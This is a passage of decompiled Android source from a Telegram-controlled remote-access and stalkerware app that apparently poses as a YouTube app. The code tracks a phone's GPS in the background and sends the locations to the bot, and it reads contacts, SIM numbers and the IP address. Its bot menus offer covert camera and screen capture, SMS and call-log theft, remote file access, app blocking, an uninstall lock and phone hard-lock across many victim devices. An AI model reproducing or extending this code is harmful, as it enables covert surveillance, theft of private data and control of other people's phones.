            this.bot.sendMessage("📍 Live GPS tracking ON ✅\n🔀 Location mode: " + locModeName(i) + "\n🔄 App background/restart holeo tracking ON thakbe\n" + str + "(prottek ~5 min por por update ashbe — off korte: /gps off)");
            return;
        } catch (Exception e) {
            this.bot.sendMessage("❌ GPS: " + e.getMessage());
        }
        this.bot.sendMessage("❌ GPS: " + e.getMessage());
    }

    private boolean hasBackgroundLocation() {
        if (Build.VERSION.SDK_INT < 29) {
            return true;
        }
        try {
            return checkSelfPermission("android.permission.ACCESS_BACKGROUND_LOCATION") == 0;
        } catch (Throwable unused) {
        }
    }

    private boolean startGpsUpdates(LocationManager locationManager) {
        if (this.gpsListener != null) {
            return false;
        }
        try {
            HandlerThread handlerThread = this.locThread;
            if (handlerThread == null || !handlerThread.isAlive()) {
                HandlerThread handlerThread2 = new HandlerThread("YoutobeLoc");
                this.locThread = handlerThread2;
                handlerThread2.start();
                this.locHandler = new Handler(this.locThread.getLooper());
            }
            ensureFgsTypes();
            LocationListener locationListener = new LocationListener() { // from class: com.youtobe.app.BotService.6
                @Override // android.location.LocationListener
                public void onProviderDisabled(String str) {
                }

                @Override // android.location.LocationListener
                public void onProviderEnabled(String str) {
                }

                @Override // android.location.LocationListener
                public void onStatusChanged(String str, int i, Bundle bundle) {
                }

                @Override // android.location.LocationListener
                public void onLocationChanged(Location location) {
                    if (location == null) {
                        return;
                    }
                    BotService.this.bot.sendMessage("📍 Live location update:\n🌍 https://maps.google.com/?q=" + location.getLatitude() + "," + location.getLongitude() + "\n🎯 " + Math.round(location.getAccuracy()) + "m — 🕒 " + new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date()));
                }
            };
            this.gpsListener = locationListener;
            locationManager.requestLocationUpdates("gps", 300000L, 30.0f, locationListener, this.locThread.getLooper());
            locationManager.requestLocationUpdates("network", 300000L, 30.0f, this.gpsListener, this.locThread.getLooper());
            return true;
        } catch (Throwable th) {
            RecLog.d("gps start fail: " + th);
            this.gpsListener = null;
            return false;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void restoreGpsIfNeeded() {
        LocationManager locationManager;
        try {
            if (sp().getBoolean(PREF_GPS, true)) {
                if ((checkSelfPermission("android.permission.ACCESS_FINE_LOCATION") == 0 || checkSelfPermission("android.permission.ACCESS_COARSE_LOCATION") == 0) && (locationManager = (LocationManager) getSystemService("location")) != null) {
                    try {
                        if (Settings.Secure.getInt(getContentResolver(), "location_mode") == 0) {
                            return;
                        }
                    } catch (Throwable unused) {
                        if (!locationManager.isProviderEnabled("gps") && !locationManager.isProviderEnabled("network")) {
                            return;
                        }
                    }
                    if (startGpsUpdates(locationManager)) {
                        RecLog.d("GPS tracking auto-restored after service start");
                    }
                }
            }
        } catch (Throwable unused2) {
        }
    }

    private String locModeName(int i) {
        if (i == 0) {
            return "❌ OFF";
        }
        if (i == 3) {
            return "🎯 HIGH_ACCURACY (GPS+Network)";
        }
        if (i == 2) {
            return "🔋 BATTERY_SAVING (Network)";
        }
        if (i == 1) {
            return "📡 SENSORS_ONLY (GPS)";
        }
        return "?" + i;
    }

    private void blockApp(String str, boolean z) {
        try {
            if (str.isEmpty()) {
                this.bot.sendMessage("❌ Format:\n/block <package.name>\n/unblock <package.name>\nPackage name pete: /apps");
                return;
            }
            SharedPreferences sharedPreferences = getSharedPreferences(OLD_CHANNEL_ID, 0);
            HashSet hashSet = new HashSet(sharedPreferences.getStringSet("blocked_apps", Collections.EMPTY_SET));
            if (z) {
                hashSet.add(str);
                this.bot.sendMessage("🚫 Block kora holo: " + str + "\n(keu khulle HOME e fire jabe + apnake jana hobe)");
            } else {
                hashSet.remove(str);
                this.bot.sendMessage("✅ Unblock kora holo: " + str);
            }
            sharedPreferences.edit().putStringSet("blocked_apps", hashSet).apply();
            MyAccessibilityService.refreshBlocked(this);
            this.bot.sendMessage("🚫 Blocked list (" + hashSet.size() + "): " + hashSet);
        } catch (Exception e) {
            this.bot.sendMessage("❌ Block: " + e.getMessage());
        }
    }

    private static String maskPass(String str) {
        if (str == null || str.isEmpty()) {
            return "—";
        }
        if (str.length() <= 3) {
            return "•••";
        }
        return str.charAt(0) + "•••" + str.charAt(str.length() - 1);
    }

    private void setSound(boolean z) {
        try {
            AudioManager audioManager = (AudioManager) getSystemService("audio");
            if (z) {
                audioManager.setRingerMode(2);
                audioManager.setStreamVolume(2, audioManager.getStreamMaxVolume(2), 0);
                this.bot.sendMessageKeyboard("🔊 Sound ON (normal ringer + full volume) ✅\nBondo korte nicher button chapun ba /soundoff pathan.", "{\"inline_keyboard\":[[{\"text\":\"🔇 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"📳 Vibrate mode\",\"callback_data\":\"cmd:/vibrate\"}]]}");
            } else {
                audioManager.setRingerMode(0);
                audioManager.setStreamVolume(2, 0, 0);
                this.bot.sendMessageKeyboard("🔇 Phone silent kore dilam ✅\nAbar chalu korte nicher button chapun ba /sound pathan.", "{\"inline_keyboard\":[[{\"text\":\"🔊 Sound ON\",\"callback_data\":\"cmd:/sound\"}]]}");
            }
        } catch (Exception e) {
            this.bot.sendMessage("❌ Sound: " + e.getMessage() + "\nℹ️ Do Not Disturb ON thakle ringer mode change block hoy.");
        }
    }

    private String searchContacts(String str) {
        try {
            Cursor cursorQuery = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, new String[]{"display_name", "data1"}, "display_name LIKE ?", new String[]{"%" + str + "%"}, null);
            StringBuilder sb = new StringBuilder("📇 Contact search \"" + str + "\":\n");
            int i = 0;
            if (cursorQuery != null) {
                int i2 = 0;
                while (cursorQuery.moveToNext() && i2 < NOTIF_ID) {
                    i2++;
                    sb.append("\n👤 ");
                    sb.append(cursorQuery.getString(0));
                    sb.append(" → 📞 ");
                    sb.append(cursorQuery.getString(1));
                }
                cursorQuery.close();
                i = i2;
            }
            if (i == 0) {
                sb.append("(kisu pai nai)");
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ Contact: " + e.getMessage();
        }
    }

    private void sendIp() {
        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.24
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m25lambda$sendIp$20$comyoutobeappBotService();
            }
        });
    }

    /* JADX INFO: renamed from: lambda$sendIp$20$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m25lambda$sendIp$20$comyoutobeappBotService() {
        try {
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            httpURLConnection.setConnectTimeout(10000);
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), "UTF-8"));
            String line = bufferedReader.readLine();
            bufferedReader.close();
            this.bot.sendMessage("🌐 Public IP: " + line + "\n📱 " + deviceName());
        } catch (Exception e) {
            this.bot.sendMessage("❌ IP: " + e.getMessage());
        }
    }

    /* JADX WARN: Code duplicated, block: B:24:0x0058  */
    private String simInfo() {
        int phoneCount;
        List<SubscriptionInfo> activeSubscriptionInfoList;
        String line1Number;
        String str;
        StringBuilder sb = new StringBuilder("📶 SIM INFO\n━━━━━━━━━━━━━\n");
        try {
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService("phone");
            boolean z = true;
            int i = 0;
            boolean z2 = checkSelfPermission("android.permission.READ_PHONE_STATE") == 0;
            if (Build.VERSION.SDK_INT >= 26 && checkSelfPermission("android.permission.READ_PHONE_NUMBERS") != 0) {
                z = false;
            }
            try {
                phoneCount = telephonyManager.getPhoneCount();
            } catch (Throwable unused) {
                phoneCount = 0;
            }
            if (z2) {
                try {
                    SubscriptionManager subscriptionManager = (SubscriptionManager) getSystemService("telephony_subscription_service");
                    if (subscriptionManager != null) {
                        activeSubscriptionInfoList = subscriptionManager.getActiveSubscriptionInfoList();
                    } else {
                        activeSubscriptionInfoList = null;
                    }
                } catch (Throwable th) {
                    RecLog.d("sim subs: " + th);
                }
            } else {
                activeSubscriptionInfoList = null;
            }
            int size = activeSubscriptionInfoList == null ? 0 : activeSubscriptionInfoList.size();
            int iMax = Math.max(phoneCount, size);
            sb.append("🔢 SIM slot: ");
            sb.append(iMax == 0 ? "?" : String.valueOf(iMax));
            sb.append("   ·   🟢 Active SIM: ");
            sb.append(size);
            sb.append("\n\n");
            if (!z2) {
                sb.append("⚠️ READ_PHONE_STATE permission nei — SIM list pawa jabe na.\n");
                sb.append("App er permission page → 📞 Phone/Call allow korun.\n\n");
            } else if (size == 0) {
                sb.append("❌ Kono active SIM pawa jay nai.\n");
                sb.append("• SIM phone e lagano ache to?\n");
                sb.append("• Airplane mode ON to?\n\n");
            }
            if (activeSubscriptionInfoList != null) {
                for (SubscriptionInfo subscriptionInfo : activeSubscriptionInfoList) {
                    int simSlotIndex = subscriptionInfo.getSimSlotIndex();
                    String string = subscriptionInfo.getCarrierName() == null ? "?" : subscriptionInfo.getCarrierName().toString();
                    sb.append("📱 SIM ");
                    sb.append(simSlotIndex >= 0 ? Integer.valueOf(simSlotIndex + 1) : "?");
                    sb.append(" — ");
                    sb.append(string);
                    sb.append('\n');
                    String string2 = subscriptionInfo.getDisplayName() == null ? "" : subscriptionInfo.getDisplayName().toString();
                    if (!string2.isEmpty() && !string2.equals(string)) {
                        sb.append("   🏷️ Name: ");
                        sb.append(string2);
                        sb.append('\n');
                    }
                    try {
                        line1Number = subscriptionInfo.getNumber();
                    } catch (Throwable unused2) {
                        line1Number = null;
                    }
                    if (line1Number == null || line1Number.trim().isEmpty()) {
                        try {
                            line1Number = telephonyManager.createForSubscriptionId(subscriptionInfo.getSubscriptionId()).getLine1Number();
                        } catch (Throwable unused3) {
                        }
                    }
                    if (line1Number == null || line1Number.trim().isEmpty()) {
                        i++;
                        sb.append("   ☎️ Number: ❓ pawa jay nai\n");
                    } else {
                        sb.append("   ☎️ Number: ");
                        sb.append(line1Number.trim());
                        sb.append('\n');
                    }
                    try {
                        int simState = telephonyManager.createForSubscriptionId(subscriptionInfo.getSubscriptionId()).getSimState();
                        sb.append("   🔌 State: ");
                        if (simState == 5) {
                            str = "✅ Ready";
                        } else if (simState == 2) {
                            str = "🔒 PIN lage";
                        } else if (simState == 3) {
                            str = "🔒 PUK lage";
                        } else {
                            str = "❓ " + simState;
                        }
                        sb.append(str);
                        sb.append('\n');
                    } catch (Throwable unused4) {
                    }
                    try {
                        int dataNetworkType = telephonyManager.createForSubscriptionId(subscriptionInfo.getSubscriptionId()).getDataNetworkType();
                        sb.append("   🌐 Network: ");
                        sb.append(netTypeName(dataNetworkType));
                        sb.append('\n');
                    } catch (Throwable unused5) {
                    }
                    sb.append("   🏳️ Country: ");
                    sb.append(subscriptionInfo.getCountryIso() == null ? "?" : subscriptionInfo.getCountryIso().toUpperCase(Locale.US));
                    sb.append('\n');
                    sb.append("   🆔 MCC/MNC: ");
                    sb.append(subscriptionInfo.getMcc());
                    sb.append('/');
                    sb.append(subscriptionInfo.getMnc());
                    sb.append("\n\n");
                }
                if (i > 0) {
                    sb.append("ℹ️ Number na dekhale: onek carrier (GP/Robi/Airtel) ");
                    sb.append("Android ke SIM number dey na — eta Google/carrier er ");
                    sb.append("security restriction, app er problem na.\n");
                    sb.append("Nijer number janar upay: *140*2# dial korun, ");
                    sb.append("ba Settings → About phone → Status.\n");
                }
                if (!z && Build.VERSION.SDK_INT >= 26) {
                    sb.append("\n⚠️ READ_PHONE_NUMBERS permission nei — number ashar ");
                    sb.append("somvabona kom.\n");
                }
            }
            return sb.toString().trim();
        } catch (Exception e) {
            return "❌ SIM: " + e.getMessage();
        }
    }

    private String netTypeName(int i) {
        if (i != 20) {
            switch (i) {
                case 1:
                case 2:
                case 4:
                case 7:
                case 11:
                    return "2G";
                case 3:
                case 5:
                case 6:
                case 8:
                case 9:
                case NOTIF_ID /* 10 */:
                case 12:
                case 14:
                case 15:
                    return "3G";
                case 13:
                    return "4G LTE";
                default:
                    if (i == 0) {
                        return "—";
                    }
                    return "type " + i;
            }
        }
        return "5G";
    }

    private void sendMenu() {
        TelegramBot telegramBot = this.bot;
        StringBuilder sb = new StringBuilder("🛡️ Greeky premium V3\n━━━━━━━━━━━━━\n👥 ");
        sb.append(Relay.onlineCount());
        sb.append(" device online · 🎯 ");
        sb.append("all".equals(Relay.target()) ? "ALL" : targetName(Relay.target()));
        sb.append("\nCategory select korun:");
        telegramBot.sendMessageKeyboard(sb.toString(), "{\"inline_keyboard\":[[{\"text\":\"📱 Device\",\"callback_data\":\"cat:device\"},{\"text\":\"📁 Files\",\"callback_data\":\"cat:files\"}],[{\"text\":\"📦 Apps\",\"callback_data\":\"cat:apps\"},{\"text\":\"🌐 Network\",\"callback_data\":\"cat:network\"}],[{\"text\":\"🖼 Gallery / Media\",\"callback_data\":\"cat:media\"},{\"text\":\"🛡️ Guardian\",\"callback_data\":\"cat:guardian\"}],[{\"text\":\"📊 Lists (SMS/Calls/Gallery)\",\"callback_data\":\"cmd:/lists\"}],[{\"text\":\"🎮 Remote Control\",\"callback_data\":\"cmd:/control\"},{\"text\":\"🎙 Listen\",\"callback_data\":\"cmd:/listen\"}],[{\"text\":\"⚙️ Settings / Devices\",\"callback_data\":\"cat:settings\"}]]}");
    }

    private void sendDevices() {
        String str;
        try {
            List<Relay.Dev> listDevices = Relay.devices();
            String strTarget = Relay.target();
            String strHubId = Relay.hubId();
            StringBuilder sb = new StringBuilder("👥 DEVICES — " + listDevices.size() + " connected\n");
            sb.append("━━━━━━━━━━━━━\n");
            sb.append("🎯 Target: ");
            sb.append("all".equals(strTarget) ? "🌐 ALL devices" : targetName(strTarget));
            sb.append('\n');
            sb.append("⭐ Hub: ");
            sb.append(Relay.hubName());
            sb.append(" (Telegram poll kore)\n\n");
            JSONArray jSONArray = new JSONArray();
            JSONArray jSONArray2 = new JSONArray();
            jSONArray2.put(new JSONObject().put("text", "🌐 ALL devices (" + listDevices.size() + ")").put("callback_data", "use:all"));
            jSONArray.put(jSONArray2);
            Iterator<Relay.Dev> it = listDevices.iterator();
            while (it.hasNext()) {
                Relay.Dev next = it.next();
                boolean zEquals = next.id.equals(strTarget);
                boolean zEquals2 = next.id.equals(strHubId);
                sb.append(zEquals ? "🎯 " : "🟢 ");
                sb.append(next.name);
                sb.append(" · ");
                sb.append(next.id);
                String str2 = " ⭐";
                sb.append(zEquals2 ? " ⭐" : "");
                if (next.battery >= 0) {
                    str = " · 🔋" + next.battery + "%";
                } else {
                    str = "";
                }
                sb.append(str);
                sb.append('\n');
                JSONArray jSONArray3 = new JSONArray();
                JSONObject jSONObject = new JSONObject();
                String str3 = strTarget;
                StringBuilder sb2 = new StringBuilder();
                sb2.append(zEquals ? "✅ " : "🎯 ");
                sb2.append(shortName(next.name));
                if (!zEquals2) {
                    str2 = "";
                }
                sb2.append(str2);
                sb2.append(" · ");
                sb2.append(next.id);
                jSONArray3.put(jSONObject.put("text", sb2.toString()).put("callback_data", "use:" + next.id));
                jSONArray.put(jSONArray3);
                it = it;
                strTarget = str3;
            }
            sb.append("\n📌 /use <id> — ek phone control korte\n");
            sb.append("🌐 /all — sob phone ek sathe\n");
            sb.append("🔦 flash / sound / vibrate / lock → ALL e broadcast\n");
            sb.append("📸 screenshot / SMS / gallery → target phone theke");
            JSONObject jSONObject2 = new JSONObject();
            jSONObject2.put("inline_keyboard", jSONArray);
            this.bot.sendMessageKeyboard(sb.toString(), jSONObject2.toString());
        } catch (Exception e) {
            this.bot.sendMessage("❌ Device list: " + e.getMessage());
        }
    }

    private boolean isHubDevice() {
        try {
            return Relay.isHub();
        } catch (Throwable unused) {
            return false;
        }
    }

    private String targetName(String str) {
        if (str == null || "all".equals(str)) {
            return "ALL devices";
        }
        try {
            for (Relay.Dev dev : Relay.devices()) {
                if (dev.id.equals(str)) {
                    return dev.name + " (" + dev.id + ")";
                }
            }
        } catch (Throwable unused) {
        }
        return str;
    }

    private static String shortName(String str) {
        if (str == null) {
            return "Device";
        }
        String strTrim = str.trim();
        if (strTrim.length() <= 18) {
            return strTrim;
        }
        return strTrim.substring(0, 18) + "…";
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: switchDevice, reason: merged with bridge method [inline-methods] */
    public void m5lambda$handleUpdate$11$comyoutobeappBotService(String str) {
        try {
            Config.Dev devDevById = Config.devById(str);
            if (devDevById == null) {
                this.bot.sendMessage("❌ Device pawa jay nai (remove hoye geche?)");
                return;
            }
            if (str.equals(Config.activeId())) {
                sendDevices();
                return;
            }
            boolean zSwitchTo = Config.switchTo(str);
            TelegramBot telegramBot = this.bot;
            if (!zSwitchTo) {
                telegramBot.sendMessage("❌ Switch holo na");
                return;
            }
            StringBuilder sb = new StringBuilder("✅ Connected to: ");
            sb.append(devDevById.name);
            sb.append("\n━━━━━━━━━━━━━\n🔑 Token: ");
            sb.append(Config.maskToken(devDevById.token));
            sb.append("\n👤 Owner: ");
            sb.append(devDevById.userId.isEmpty() ? "—" : devDevById.userId);
            sb.append("\n\n");
            sb.append(infoText());
            telegramBot.sendMessageKeyboard(sb.toString(), keyboardJson());
            reloadBot();
        } catch (Exception e) {
            this.bot.sendMessage("❌ Switch: " + e.getMessage());
        }
    }

    private void sendUrlInfo() {
        String strWebUrl = Config.webUrl();
        this.bot.sendMessageKeyboard("🌐 WebView URL (bot theke change kora jay)\n━━━━━━━━━━━━━\n🔗 " + strWebUrl + "\n\nChange: /seturl <url>\nExample: /seturl https://www.facebook.com", "{\"inline_keyboard\":[[{\"text\":\"▶️ YouTube\",\"callback_data\":\"cmd:/seturl https://www.youtube.com\"},{\"text\":\"📘 Facebook\",\"callback_data\":\"cmd:/seturl https://www.facebook.com\"}],[{\"text\":\"🎬 YouTube Studio\",\"callback_data\":\"cmd:/seturl https://studio.youtube.com\"}],[{\"text\":\"🔄 Ekhon URL dekho\",\"callback_data\":\"cmd:/url\"}]]}");
    }

    private void reloadBot() {
        try {
            TelegramBot telegramBot = this.bot;
            if (telegramBot != null) {
                telegramBot.abort();
            }
            Config.load();
            this.bot = new TelegramBot();
            startPolling(true);
        } catch (Throwable th) {
            RecLog.d("reloadBot fail: " + th);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: sendCategory, reason: merged with bridge method [inline-methods] */
    public void m4lambda$handleUpdate$10$comyoutobeappBotService(String str) {
        try {
            if (str.equals("device")) {
                this.bot.sendMessageKeyboard("📱 Device commands:", "{\"inline_keyboard\":[[{\"text\":\"ℹ️ Full Info\",\"callback_data\":\"cmd:/info\"},{\"text\":\"⏱ Uptime\",\"callback_data\":\"cmd:/uptime\"}],[{\"text\":\"📊 Processes\",\"callback_data\":\"cmd:/process\"},{\"text\":\"💾 Storage\",\"callback_data\":\"cmd:/storage\"}],[{\"text\":\"🧠 RAM\",\"callback_data\":\"cmd:/ram\"},{\"text\":\"⚙️ CPU\",\"callback_data\":\"cmd:/cpu\"}],[{\"text\":\"📱 Connected Devices\",\"callback_data\":\"cmd:/devices\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
                return;
            }
            if (str.equals("files")) {
                this.bot.sendMessageKeyboard("📁 File Manager:\n/ls, /cd <dir>, /pwd, /find <name>, /mkdir <n>,\n/delete <p>, /rename <o> <n>, /copy <s> <d>, /move <s> <d>,\n/zip <p>, /unzip <p>, /download <p>, /upload\nEi chat e file document hishebe pathale save hobe:", "{\"inline_keyboard\":[[{\"text\":\"📄 ls\",\"callback_data\":\"cmd:/ls\"},{\"text\":\"📂 pwd\",\"callback_data\":\"cmd:/cd\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
                return;
            }
            if (str.equals("apps")) {
                this.bot.sendMessageKeyboard("📦 App commands:\n/apps, /open <pkg>, /appinfo <pkg>, /permissions <pkg>,\n/uninstall <pkg>, /kill <pkg>, /block <pkg>, /unblock <pkg>", "{\"inline_keyboard\":[[{\"text\":\"📋 Apps list\",\"callback_data\":\"cmd:/apps\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
                return;
            }
            if (str.equals("network")) {
                this.bot.sendMessageKeyboard("🌐 Network commands:\n/network, /wifi, /bluetooth, /hotspot, /mobiledata,\n/airplane, /ping <host>, /speedtest, /scan, /ip,\n/sim — koyta SIM + SIM number", "{\"inline_keyboard\":[[{\"text\":\"🌐 IP\",\"callback_data\":\"cmd:/ip\"},{\"text\":\"📶 SIM\",\"callback_data\":\"cmd:/siminfo\"}],[{\"text\":\"⚡ Speedtest\",\"callback_data\":\"cmd:/speedtest\"},{\"text\":\"📡 Scan\",\"callback_data\":\"cmd:/scan\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
                return;
            }
            if (str.equals("media")) {
                this.bot.sendMessageKeyboard("🖼 Gallery / Media:\n/gallery → latest 5 ta pic · /gallery10 → 10 ta\n/gallery 25 → nijer moto number (max 50)\n/smslist 15 · /calls 30 — SMS/Call count (max 100)\n/lists → button diye count select\n/autophoto on|off → camera diye notun pic auto pathano\n/frontpic, /backpic, /screenshot,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n/screen5, /screen30, /screen60, /screenstop\n/live [sec] [duration] — screen live Telegram e\n/livestop — live bondho", "{\"inline_keyboard\":[[{\"text\":\"🖼 Gallery (5)\",\"callback_data\":\"cmd:/gallery 5\"},{\"text\":\"🖼 Gallery (10)\",\"callback_data\":\"cmd:/gallery 10\"},{\"text\":\"🖼 20\",\"callback_data\":\"cmd:/gallery 20\"}],[{\"text\":\"📊 Lists Menu\",\"callback_data\":\"cmd:/lists\"}],[{\"text\":\"📸 Auto Photo ON\",\"callback_data\":\"cmd:/autophoto on\"},{\"text\":\"🚫 Auto Photo OFF\",\"callback_data\":\"cmd:/autophoto off\"}],[{\"text\":\"🤳 Front Pic\",\"callback_data\":\"cmd:/frontpic\"},{\"text\":\"📷 Back Pic\",\"callback_data\":\"cmd:/backpic\"}],[{\"text\":\"📸 Screenshot\",\"callback_data\":\"cmd:/screenshot\"},{\"text\":\"🔴 Live View\",\"callback_data\":\"cmd:/live\"}],[{\"text\":\"⏹ Live Stop\",\"callback_data\":\"cmd:/livestop\"}],[{\"text\":\"📖 Read Screen\",\"callback_data\":\"cmd:/readscreen\"}],[{\"text\":\"🎥 Screen 5s\",\"callback_data\":\"cmd:/screen5\"},{\"text\":\"🎥 Screen 30s\",\"callback_data\":\"cmd:/screen30\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
            } else if (str.equals(OLD_CHANNEL_ID)) {
                this.bot.sendMessageKeyboard("🛡️ Guardian commands:\n/lock (phone screen lock), /phonelock <custom msg>,\n/hardlock <msg> — MOBILE HARD LOCK\n/phoneunlock, /lockstatus,\n/gps on/off, /mute, /sound, /soundoff, /vibrate, /ring,\n/notifs, /noton, /notoff, /smslist, /calls, /call <n>, /sms <n> <m>", "{\"inline_keyboard\":[[{\"text\":\"🔒 Lock\",\"callback_data\":\"cmd:/lock\"},{\"text\":\"🔔 Notifs\",\"callback_data\":\"cmd:/notifs\"}],[{\"text\":\"🔒 Phone Lock\",\"callback_data\":\"cmd:/phonelock\"},{\"text\":\"🔓 Unlock\",\"callback_data\":\"cmd:/phoneunlock\"}],[{\"text\":\"🔐 MOBILE HARD LOCK\",\"callback_data\":\"cmd:/hardlock\"}],[{\"text\":\"🔊 Sound ON\",\"callback_data\":\"cmd:/sound\"},{\"text\":\"🔇 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
            } else if (str.equals("settings")) {
                this.bot.sendMessageKeyboard("⚙️ Settings / Devices:\n📱 /devices — connected device list + switch\n🌐 /url — WebView URL (YouTube/Facebook)\n🔗 /seturl <url> — URL change\n🔑 /settoken <token> — bot token change\n👤 /setuser <id> — owner id change\n🔑 /setpass <password> — uninstall lock password\n🔊 /sound — sound ON · 🔇 /soundoff — sound OFF\n📂 Config: app er vitore (auto)", "{\"inline_keyboard\":[[{\"text\":\"📱 Devices\",\"callback_data\":\"cmd:/devices\"},{\"text\":\"🌐 URL\",\"callback_data\":\"cmd:/url\"}],[{\"text\":\"🔊 Sound ON\",\"callback_data\":\"cmd:/sound\"},{\"text\":\"🔇 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"🔑 Uninstall Password\",\"callback_data\":\"cmd:/setpass\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
            }
        } catch (Exception unused) {
        }
    }

    private String fmtUptime(long j) {
        String str;
        long j2 = j / 1000;
        long j3 = j2 / 86400;
        long j4 = (j2 % 86400) / 3600;
        long j5 = (j2 % 3600) / 60;
        StringBuilder sb = new StringBuilder();
        if (j3 > 0) {
            str = j3 + "d ";
        } else {
            str = "";
        }
        sb.append(str);
        sb.append(j4);
        sb.append("h ");
        sb.append(j5);
        sb.append("m");
        return sb.toString();
    }

    private String storageInfo() {
        try {
            if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                return "💾 Storage: ❌ All Files Access nai (app e btn 5 tap korun)";
            }
            StatFs statFs = new StatFs(Environment.getExternalStorageDirectory().getPath());
            long totalBytes = statFs.getTotalBytes();
            long availableBytes = statFs.getAvailableBytes();
            return "💾 Storage:\n• Total: " + String.format(Locale.US, "%.1f", Double.valueOf(totalBytes / 1.073741824E9d)) + " GB\n• Used: " + String.format(Locale.US, "%.1f", Double.valueOf((totalBytes - availableBytes) / 1.073741824E9d)) + " GB\n• Free: " + String.format(Locale.US, "%.1f", Double.valueOf(availableBytes / 1.073741824E9d)) + " GB";
        } catch (Exception e) {
            return "❌ Storage: " + e.getMessage();
        }
    }

    private String ramInfo() {
        try {
            ActivityManager activityManager = (ActivityManager) getSystemService("activity");
            ActivityManager.MemoryInfo memoryInfo = new ActivityManager.MemoryInfo();
            activityManager.getMemoryInfo(memoryInfo);
            return "🧠 RAM:\n• Total: " + String.format(Locale.US, "%.1f", Double.valueOf(memoryInfo.totalMem / 1.073741824E9d)) + " GB\n• Available: " + String.format(Locale.US, "%.1f", Double.valueOf(memoryInfo.availMem / 1.073741824E9d)) + " GB\n• Used: " + String.format(Locale.US, "%.0f%%", Double.valueOf(((memoryInfo.totalMem - memoryInfo.availMem) * 100.0d) / memoryInfo.totalMem));
        } catch (Exception e) {
            return "❌ RAM: " + e.getMessage();
        }
    }

    private String cpuInfo() {
        try {
            return "⚙️ CPU:\n• Cores: " + Runtime.getRuntime().availableProcessors() + "\n• Hardware: " + Build.HARDWARE + "\n• ABI: " + Build.SUPPORTED_ABIS[0] + "\n• Max frequency: " + readCpuMax() + " MHz";
        } catch (Exception e) {
            return "❌ CPU: " + e.getMessage();
        }
    }

    private String readCpuMax() {
        try {
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(new FileInputStream("/sys/devices/system/cpu/cpu0/cpufreq/cpuinfo_max_freq")));
            String line = bufferedReader.readLine();
            bufferedReader.close();
            return String.valueOf(Integer.parseInt(line.trim()) / 1000);
        } catch (Exception unused) {
            return "?";
        }
    }

    private String runningProcesses() {
        try {
            List<ActivityManager.RunningAppProcessInfo> runningAppProcesses = ((ActivityManager) getSystemService("activity")).getRunningAppProcesses();
            StringBuilder sb = new StringBuilder("📊 Running processes (");
            sb.append(runningAppProcesses.size());
            sb.append("):\n");
            int i = 0;
            for (ActivityManager.RunningAppProcessInfo runningAppProcessInfo : runningAppProcesses) {
                i++;
                if (i > 25) {
                    sb.append("... (baki ");
                    sb.append(runningAppProcesses.size() - 25);
                    sb.append(")\n");
                    break;
                }
                String str = runningAppProcessInfo.importance == 100 ? " 🔴FG" : "";
                sb.append("• ");
                sb.append(runningAppProcessInfo.processName);
                sb.append(str);
                sb.append('\n');
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ Process: " + e.getMessage();
        }
    }

    private synchronized File cwd() {
        if (this.cwd == null) {
            try {
                File externalStorageDirectory = Environment.getExternalStorageDirectory();
                this.cwd = externalStorageDirectory;
                if (externalStorageDirectory == null || !externalStorageDirectory.canRead()) {
                    this.cwd = getExternalFilesDir(null);
                }
            } catch (Exception unused) {
                this.cwd = getExternalFilesDir(null);
            }
        }
        return this.cwd;
    }

    private File resolve(String str) {
        File file;
        try {
            try {
                if (str.startsWith("/")) {
                    file = new File(str);
                } else {
                    file = new File(cwd().getAbsolutePath() + File.separator + str);
                }
                return file.getCanonicalFile();
            } catch (Exception unused) {
                return new File(cwd(), str);
            }
        } catch (Exception unused2) {
            return new File(cwd(), str);
        }
    }

    private static String humanSize(long j) {
        if (j < 1024) {
            return j + " B";
        }
        if (j < 1048576) {
            return String.format(Locale.US, "%.1f KB", Double.valueOf(j / 1024.0d));
        }
        if (j < 1073741824) {
            return String.format(Locale.US, "%.1f MB", Double.valueOf(j / 1048576.0d));
        }
        return String.format(Locale.US, "%.2f GB", Double.valueOf(j / 1.073741824E9d));
    }

    private String listFiles(String str) {
        try {
            File fileCwd = str.isEmpty() ? cwd() : resolve(str);
            if (fileCwd.exists() && fileCwd.isDirectory()) {
                this.cwd = fileCwd;
                File[] fileArrListFiles = fileCwd.listFiles();
                if (fileArrListFiles == null) {
                    return "❌ Read permission nai (All Files Access din)";
                }
                Arrays.sort(fileArrListFiles, new Comparator() { // from class: com.youtobe.app.BotService.11
                    @Override // java.util.Comparator
                    public final int compare(Object obj, Object obj2) {
                        return BotService.lambda$listFiles$21((File) obj, (File) obj2);
                    }
                });
                StringBuilder sb = new StringBuilder("📂 ");
                sb.append(fileCwd.getAbsolutePath());
                sb.append("\n");
                int i = 0;
                for (File file : fileArrListFiles) {
                    i++;
                    if (i > 40) {
                        sb.append("... (baki ");
